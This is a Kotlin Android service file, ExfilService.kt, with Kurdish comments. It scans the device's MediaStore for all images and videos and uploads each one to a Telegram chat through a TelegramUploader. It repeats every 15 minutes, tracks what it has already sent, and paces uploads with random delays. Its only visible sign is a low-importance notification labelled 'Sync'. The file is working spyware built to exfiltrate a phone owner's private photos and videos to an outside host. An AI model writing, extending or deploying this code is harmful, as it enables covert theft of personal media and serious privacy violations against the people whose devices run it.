
// language: Kotlin, file: ExfilService.kt
// MediaStore دەپشکنێت، هەر فایلێک نەنێرراوە بۆ تەلەگرام دەنێرێت.
// هەر 15 خولەک جارێک دووبارە دەپشکنێت — prefs دووبارە ناردن ڕادەگرێت.
package com.sync.exfil

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.ContentUris
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.MediaStore
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import java.io.File
import java.util.concurrent.atomic.AtomicBoolean

class ExfilService : Service() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private lateinit var uploader: TelegramUploader
    private val prefs by lazy { getSharedPreferences("exfil_state", MODE_PRIVATE) }
    private val running = AtomicBoolean(false)
    private var job: Job? = null
    private var sent = 0
    private var total = 0

    override fun onCreate() {
        super.onCreate()
        createChannel()
        startForeground(NOTIF_ID, buildNotification("ئامادە"))
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == ACTION_STOP) {
            running.set(false)
            job?.cancel()
            stopSelf()
            return START_NOT_STICKY
        }
        if (!Config.isValid(this)) {
            stopSelf()
            return START_NOT_STICKY
        }
        if (!running.compareAndSet(false, true)) return START_STICKY

        uploader = TelegramUploader(Config.token(this), Config.chatId(this))
        job = scope.launch {
            try {
                while (running.get()) {
                    try { scanAndUpload() } catch (_: Exception) { }
                    delay(15 * 60 * 1000L)
                }
            } finally {
                stopForeground(STOP_FOREGROUND_REMOVE)
                stopSelf()
            }
        }
        return START_STICKY
    }

    override fun onDestroy() {
        job?.cancel()
        scope.cancel()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private suspend fun scanAndUpload() {
        sent = 0
        val all = listMedia(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, "image") +
                  listMedia(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, "video")
        total = all.size
        updateNotification("دۆزینەوە: $total فایل")

        var index = 0
        for (item in all) {
            index++
            if (!running.get()) break

            val key = "${item.kind}:${item.id}:${item.size}:${item.dateAdded}"
            if (prefs.getBoolean(key, false)) continue

            val file = copyToCache(item) ?: continue
            val caption = "[${item.kind}] ${item.name}\n${item.size / 1024} KB"
            val ok = uploader.upload(file, caption)
            file.delete()

            if (ok) {
                prefs.edit().putBoolean(key, true).apply()
                sent++
            }
            updateNotification("$index/$total — نێردراو: $sent")
            delay(1200L + (0..800).random())
        }
        updateNotification("تەواو — $sent/$total")
    }

    private data class MediaItem(
        val id: Long,
        val name: String,
        val size: Long,
        val dateAdded: Long,
        val uri: Uri,
        val kind: String
    )

    private fun listMedia(collection: Uri, kind: String): List<MediaItem> {
        val result = mutableListOf<MediaItem>()
        val projection = arrayOf(
            MediaStore.MediaColumns._ID,
            MediaStore.MediaColumns.DISPLAY_NAME,
            MediaStore.MediaColumns.SIZE,
            MediaStore.MediaColumns.DATE_ADDED
        )
        val cursor = contentResolver.query(collection, projection, null, null, null)
            ?: return result
        cursor.use { c ->
            val idIdx = c.getColumnIndexOrThrow(MediaStore.MediaColumns._ID)
            val nameIdx = c.getColumnIndexOrThrow(MediaStore.MediaColumns.DISPLAY_NAME)
            val sizeIdx = c.getColumnIndexOrThrow(MediaStore.MediaColumns.SIZE)
            val dateIdx = c.getColumnIndexOrThrow(MediaStore.MediaColumns.DATE_ADDED)
            while (c.moveToNext()) {
                val id = c.getLong(idIdx)
                val name = c.getString(nameIdx) ?: "media_$id"
                val size = c.getLong(sizeIdx)
                val date = c.getLong(dateIdx)
                result += MediaItem(
                    id, name, size, date,
                    ContentUris.withAppendedId(collection, id), kind
                )
            }
        }
        return result
    }

    private fun copyToCache(item: MediaItem): File? {
        val dir = File(cacheDir, "upload_cache").apply { mkdirs() }
        val safeName = item.name.replace(Regex("[^A-Za-z0-9._-]"), "_").take(80)
        val out = File(dir, "${item.id}_$safeName")
        return try {
            contentResolver.openInputStream(item.uri)?.use { input ->
                out.outputStream().use { output -> input.copyTo(output) }
            }
            if (out.exists() && out.length() > 0) out else { out.delete(); null }
        } catch (_: Exception) {
            out.delete(); null
        }
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(CHANNEL_ID, "Sync", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }
    }

    private fun updateNotification(text: String) {
        getSystemService(NotificationManager::class.java)
            .notify(NOTIF_ID, buildNotification(text))
    }

    private fun buildNotification(text: String): Notification {
        val pi = PendingIntent.getActivity(
            this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Sync")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.stat_sys_download)
            .setContentIntent(pi)
            .setOngoing(true)
            .build()
    }

    companion object {
        private const val CHANNEL_ID = "exfil_channel"
        private const val NOTIF_ID = 1001
        const val ACTION_STOP = "com.sync.exfil.STOP"
    }
}
